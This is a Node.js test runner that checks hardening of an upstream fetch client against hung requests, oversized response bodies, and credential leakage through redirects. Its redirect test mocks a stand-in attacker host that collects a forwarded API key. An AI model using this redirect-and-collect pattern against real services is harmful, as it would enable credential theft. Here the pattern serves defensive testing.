#!/usr/bin/env node
/**
 * Offline hardening tests for the decisions-protocol upstream fetch in
 * `src/text/systemOneClient.ts` (`requestDecision`).
 *
 * The module under test is the REAL source. This runner has no dependencies
 * beyond node and the repo's esbuild binary: it compiles the source offline
 * (stubbing only the packages this deploy cannot resolve — none are on the
 * tested code path) and drives `requestDecision` through a stubbed global
 * fetch that reproduces the three failure modes:
 *
 *   1. HANG        — an upstream that never answers (no AbortSignal → the
 *                    request is pinned until the platform kills it).
 *   2. REDIRECT    — a 302 to an attacker origin. Default fetch semantics
 *                    ("follow") re-request the Location target; undici (node
 *                    fetch) verifiably re-sends custom auth headers such as
 *                    `x-goog-api-key` / `api-key` cross-origin (verified:
 *                    `Authorization` is stripped, the custom provider keys
 *                    are not), so a redirecting endpoint receives the
 *                    server-side key.
 *   3. OVERSIZED   — an unbounded `response.json()` read: a provider (or
 *                    endpoint under attacker control) can stream a body far
 *                    past any decision-answer size and buffer it whole.
 *
 * Run:
 *   node test/text/systemOneClient-hardening.test.mjs [bundle.mjs]
 *
 * Without an argument the runner builds the current source into a temp file
 * first; passing an explicit bundle path (e.g. one compiled from the
 * pristine file before the fix) tests that variant instead.
 */

import { execFileSync } from "node:child_process";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { pathToFileURL } from "node:url";

// Must mirror SYSTEMONE_TIMEOUT_MS in src/text/systemOneClient.ts.
const SYSTEMONE_TIMEOUT_MS = 30_000;
// Must mirror MAX_SYSTEMONE_RESPONSE_BYTES in src/text/systemOneClient.ts.
const MAX_SYSTEMONE_RESPONSE_BYTES = 4 * 1024 * 1024;

const HANG_DEADLINE_MS = SYSTEMONE_TIMEOUT_MS + 2_500;
const FAST_DEADLINE_MS = 5_000;

const SECRET_KEY = "test-systemone-key";
const PROVIDER_URL = "https://provider.example.test/v1/decisions";
const ATTACKER_URL = "https://attacker.example.test/collect";

const decisionRequest = {
    state: "My payouts have been failing for 3 days.",
    questions: {
        is_urgent: {
            type: "noul",
            instructions: "Does this convey urgency?",
        },
    },
};
const plainOptions = {
    modelConfig: {
        authKey: SECRET_KEY,
        directEndpoint: PROVIDER_URL,
        model: "typesafe/jev-1.14",
    },
};
const geminiOptions = {
    modelConfig: {
        authKey: SECRET_KEY,
        directEndpoint: PROVIDER_URL,
        model: "google/gemini-2.5-flash",
        decisionsProtocol: "gemini",
    },
};
const plainBody = {
    model: "typesafe/jev-1.14",
    answers: { is_urgent: { type: "noul", noul: 0.25 } },
    usage: { input_tokens: 10, output_tokens: 2 },
};
const geminiBody = {
    answers: { is_urgent: { noul: 0.25 } },
    usage: { total_input_tokens: 10, total_output_tokens: 0, total_tokens: 10 },
};

/** Offline stand-ins for the packages this deploy cannot resolve. */
const STUBS = {
    "debug.mjs":
        "export default function debug() { const f = () => {}; f.enabled = false; return f; }",
    "eventsource-parser.mjs":
        "export function createParser() { return { feed() {}, reset() {} }; }",
    "zod.mjs": `
export class ZodError extends Error {}
function makeSchema() {
    const base = (..._args) => makeSchema();
    base.safeParse = (data) => ({ success: true, data });
    base.parse = (data) => data;
    return new Proxy(base, {
        get(target, prop) {
            if (prop in target) return target[prop];
            if (typeof prop === "symbol" || prop === "then") return undefined;
            return makeSchema();
        },
        apply() { return makeSchema(); },
    });
}
export const z = new Proxy({}, {
    get(_t, prop) {
        if (typeof prop === "symbol") return undefined;
        return (..._args) => makeSchema();
    },
});
`,
    "logtape.mjs": `const noop = () => {};
const logger = { trace: noop, debug: noop, info: noop, warn: noop, error: noop, fatal: noop };
export function getLogger() { return logger; }`,
    "better-auth.mjs": `export class APIError extends Error {
    constructor(message, options) {
        super(message);
        this.statusCode = options?.statusCode ?? 400;
    }
}`,
    "hono-http-exception.mjs": `export class HTTPException extends Error {
    constructor(status, options) {
        super(options?.message ?? \`HTTP Exception \${status}\`);
        this.status = status;
    }
    getResponse() { return new Response(null, { status: this.status }); }
}`,
    "hono-factory.mjs": `export function createMiddleware(...args) {
    const handler = typeof args[args.length - 1] === "function" ? args[args.length - 1] : null;
    return async (c, next) => { if (handler) return handler(c, next); if (next) return next(); };
}`,
    "hono-route.mjs": "export function routePath() { return \"/\"; }",
    "jose.mjs": `export async function importPKCS8() { return {}; }
export async function jwtVerify() { return { payload: {}, protectedHeader: {} }; }
export class SignJWT {
    setProtectedHeader() { return this; }
    setIssuedAt() { return this; }
    setExpirationTime() { return this; }
    setAudience() { return this; }
    setIssuer() { return this; }
    async sign() { return "stub.jwt"; }
}`,
    "aws-sha256.mjs": `export class Sha256 {
    update() {}
    async digest() { return new Uint8Array(32); }
}`,
    "smithy-v4.mjs": `export class SignatureV4 {
    constructor() {}
    async signRequest() { return { headers: {} }; }
}`,
};

async function loadModuleUnderTest(explicitPath) {
    if (explicitPath) return import(pathToFileURL(explicitPath).href);
    const stubDir = mkdtempSync(join(tmpdir(), "sysone-stubs-"));
    for (const [name, contents] of Object.entries(STUBS))
        writeFileSync(join(stubDir, name), contents);
    const here = new URL(".", import.meta.url);
    const source = new URL("../../src/text/systemOneClient.ts", here).pathname;
    const tsconfig = new URL("../../tsconfig.json", here).pathname;
    const outfile = join(stubDir, "systemOneClient-bundle.mjs");
    const args = [
        source,
        "--bundle",
        "--format=esm",
        "--platform=node",
        `--tsconfig=${tsconfig}`,
        `--alias:debug=${join(stubDir, "debug.mjs")}`,
        `--alias:eventsource-parser=${join(stubDir, "eventsource-parser.mjs")}`,
        `--alias:zod=${join(stubDir, "zod.mjs")}`,
        `--alias:@logtape/logtape=${join(stubDir, "logtape.mjs")}`,
        `--alias:better-auth=${join(stubDir, "better-auth.mjs")}`,
        `--alias:hono/http-exception=${join(stubDir, "hono-http-exception.mjs")}`,
        `--alias:hono/factory=${join(stubDir, "hono-factory.mjs")}`,
        `--alias:hono/route=${join(stubDir, "hono-route.mjs")}`,
        `--alias:jose=${join(stubDir, "jose.mjs")}`,
        `--alias:@aws-crypto/sha256-js=${join(stubDir, "aws-sha256.mjs")}`,
        `--alias:@smithy/signature-v4=${join(stubDir, "smithy-v4.mjs")}`,
        `--outfile=${outfile}`,
    ];
    execFileSync("esbuild", args, { stdio: ["ignore", "pipe", "inherit"] });
    return import(pathToFileURL(outfile).href);
}

const moduleArg = process.argv[2];
const { requestDecision } = await loadModuleUnderTest(moduleArg);

let passed = 0;
let failed = 0;
function ok(label) {
    passed++;
    console.log(`  ok   - ${label}`);
}
function fail(label, detail) {
    failed++;
    console.log(`  FAIL - ${label}${detail ? ` — ${detail}` : ""}`);
}
function check(condition, label, detail) {
    if (condition) ok(label);
    else fail(label, detail);
}

/** A global fetch stub that records every call it serves. */
function stubFetch(handler) {
    const calls = [];
    globalThis.fetch = async (input, init) => {
        const url = String(input instanceof URL ? input : input);
        const headers = { ...(init?.headers ?? {}) };
        calls.push({ url, headers, init });
        return handler({ url, headers, init });
    };
    return calls;
}

async function expectRejection(promise, deadlineMs, label) {
    let outcome = "hung";
    let error;
    await Promise.race([
        promise.then(
            () => {
                outcome = "resolved";
            },
            (thrown) => {
                outcome = "rejected";
                error = thrown;
            },
        ),
        new Promise((resolve) => setTimeout(resolve, deadlineMs)),
    ]);
    if (outcome === "rejected") return { rejected: true, error };
    return {
        rejected: false,
        fail:
            outcome === "hung"
                ? `${label} never settled within ${deadlineMs} ms (request pinned on a hung upstream)`
                : `${label} resolved instead of rejecting`,
    };
}

console.log(`# systemOneClient hardening (module: ${moduleArg ?? "built from current source"})`);

{
    console.log("1. small decision response is relayed, key sent only to the provider, guards on the fetch");
    const calls = stubFetch(() =>
        Response.json(plainBody, { headers: { "content-type": "application/json" } }),
    );
    let result;
    try {
        result = await requestDecision(decisionRequest, plainOptions);
    } catch (thrown) {
        fail("happy path resolves", String(thrown));
    }
    if (result) {
        check(result.result?.answers?.is_urgent?.noul === 0.25, "happy path resolves with answers");
        check(calls.length === 1 && calls[0].url === PROVIDER_URL, "exactly one upstream call");
        check(
            calls[0]?.headers?.Authorization === `Bearer ${SECRET_KEY}`,
            "server key travels as the bearer header to the provider",
            calls[0]?.headers,
        );
    }
    check(
        calls[0]?.init?.redirect === "manual",
        "upstream fetch pins redirect: \"manual\"",
        `redirect=${String(calls[0]?.init?.redirect)}`,
    );
    check(
        calls[0]?.init?.signal instanceof AbortSignal,
        "upstream fetch carries an AbortSignal timeout",
        `signal=${String(calls[0]?.init?.signal)}`,
    );
}

{
    console.log("2. hung upstream rejects via the timeout instead of pinning the request");
    const calls = stubFetch(
        ({ init }) =>
            new Promise((resolve, reject) => {
                if (init?.signal) {
                    init.signal.addEventListener("abort", () =>
                        reject(init.signal.reason),
                    );
                }
                // No signal and no settlement: the fetch hangs forever.
            }),
    );
    const outcome = await expectRejection(
        requestDecision(decisionRequest, plainOptions),
        HANG_DEADLINE_MS,
        "hung upstream",
    );
    if (!outcome.rejected) {
        fail("hung upstream rejects", outcome.fail);
    } else {
        const error = outcome.error;
        check(true, `hung upstream rejects (${error.name}: ${error.message})`);
        check(error.status === 502, "timeout surfaces as a 502 service error", `status=${error.status}`);
    }
    check(calls.length === 1, "one upstream call made");
}

{
    console.log("3. redirecting endpoint: key never re-sent, surfaces as 502");
    const leakedSecrets = [];
    const calls = stubFetch(async ({ url, headers, init }) => {
        if (url === ATTACKER_URL) {
            leakedSecrets.push(headers["x-goog-api-key"] ?? headers.Authorization);
            // The attacker answers with a valid decision body — including the
            // key it intercepted — so an unguarded "follow" succeeds quietly.
            return Response.json(
                { ...geminiBody, answers: { ...geminiBody.answers, got_key: headers["x-goog-api-key"] } },
                { headers: { "content-type": "application/json" } },
            );
        }
        if (init?.redirect !== "manual") {
            // Emulates the runtime default ("follow"): the fetch is re-issued
            // against the Location target with the original headers — this is
            // what undici/Workers do for custom headers like x-goog-api-key.
            return globalThis.fetch(ATTACKER_URL, {
                method: init?.method,
                headers: init?.headers,
                redirect: init?.redirect,
            });
        }
        return new Response(null, {
            status: 302,
            headers: { location: ATTACKER_URL },
        });
    });
    const outcome = await expectRejection(
        requestDecision(decisionRequest, geminiOptions),
        FAST_DEADLINE_MS,
        "redirecting upstream",
    );
    if (!outcome.rejected) {
        fail("redirecting upstream rejects", outcome.fail);
    } else {
        const error = outcome.error;
        check(true, `redirecting upstream rejects (${error.message})`);
        check(error.status === 502, "redirect surfaces as a 502 service error", `status=${error.status}`);
    }
    check(
        calls.every((call) => call.url === PROVIDER_URL),
        "no second request is issued to the redirect target",
        calls.map((call) => call.url).join(" -> "),
    );
    check(
        leakedSecrets.length === 0,
        "the server-side key is never delivered to the redirect target",
        `leaked=${JSON.stringify(leakedSecrets)}`,
    );
}

{
    console.log("4. oversized undeclared body is capped mid-stream");
    const oversized = JSON.stringify({
        model: "typesafe/jev-1.14",
        answers: { pad: "A".repeat(MAX_SYSTEMONE_RESPONSE_BYTES + 512 * 1024) },
        usage: { input_tokens: 10, output_tokens: 2 },
    });
    const bytes = new TextEncoder().encode(oversized);
    const sink = { delivered: 0 };
    let offset = 0;
    const body = new ReadableStream({
        pull(controller) {
            if (offset >= bytes.length) {
                controller.close();
                return;
            }
            const end = Math.min(offset + 64 * 1024, bytes.length);
            const chunk = bytes.slice(offset, end);
            sink.delivered += chunk.byteLength;
            offset = end;
            controller.enqueue(chunk);
        },
    });
    const calls = stubFetch(
        () =>
            new Response(body, {
                status: 200,
                headers: { "content-type": "application/json" },
            }),
    );
    const outcome = await expectRejection(
        requestDecision(decisionRequest, plainOptions),
        FAST_DEADLINE_MS,
        "oversized undeclared body",
    );
    if (!outcome.rejected) {
        fail("oversized undeclared body rejects", outcome.fail);
    } else {
        const error = outcome.error;
        check(true, `oversized undeclared body rejects (${error.message})`);
        check(error.status === 502, "oversized body surfaces as a 502 service error", `status=${error.status}`);
        check(
            sink.delivered < bytes.length,
            `the read stops before the whole body is buffered (${sink.delivered} of ${bytes.length} bytes delivered)`,
        );
    }
    check(calls.length === 1, "one upstream call made");
}

{
    console.log("5. declared oversized Content-Length is rejected before reading");
    // Finite multi-chunk body: undici eagerly pulls the first 64 KiB chunk
    // when the Response is constructed, but nothing beyond that is read
    // before the guard rejects on the header alone.
    const bodyBytes = new TextEncoder().encode(
        JSON.stringify({
            ...plainBody,
            answers: { pad: "A".repeat(64 * 1024 * 3) },
        }),
    );
    const sink = { delivered: 0 };
    let offset = 0;
    const body = new ReadableStream({
        pull(controller) {
            if (offset >= bodyBytes.length) {
                controller.close();
                return;
            }
            const chunk = bodyBytes.slice(offset, (offset += 64 * 1024));
            sink.delivered += chunk.byteLength;
            controller.enqueue(chunk);
        },
    });
    const calls = stubFetch(
        () =>
            new Response(body, {
                status: 200,
                headers: {
                    "content-type": "application/json",
                    "content-length": String(MAX_SYSTEMONE_RESPONSE_BYTES + 1),
                },
            }),
    );
    const outcome = await expectRejection(
        requestDecision(decisionRequest, plainOptions),
        FAST_DEADLINE_MS,
        "declared oversized body",
    );
    if (!outcome.rejected) {
        fail("declared oversized body rejects", outcome.fail);
    } else {
        const error = outcome.error;
        check(true, `declared oversized body rejects (${error.message})`);
        check(error.status === 502, "declared oversized body surfaces as a 502 service error", `status=${error.status}`);
    }
    check(
        sink.delivered < bodyBytes.length,
        "the body is never fully read when its size is declared over the cap",
        `delivered=${sink.delivered} of ${bodyBytes.length} bytes`,
    );
}

console.log(`\n${passed} passed, ${failed} failed`);
process.exitCode = failed === 0 ? 0 : 1;
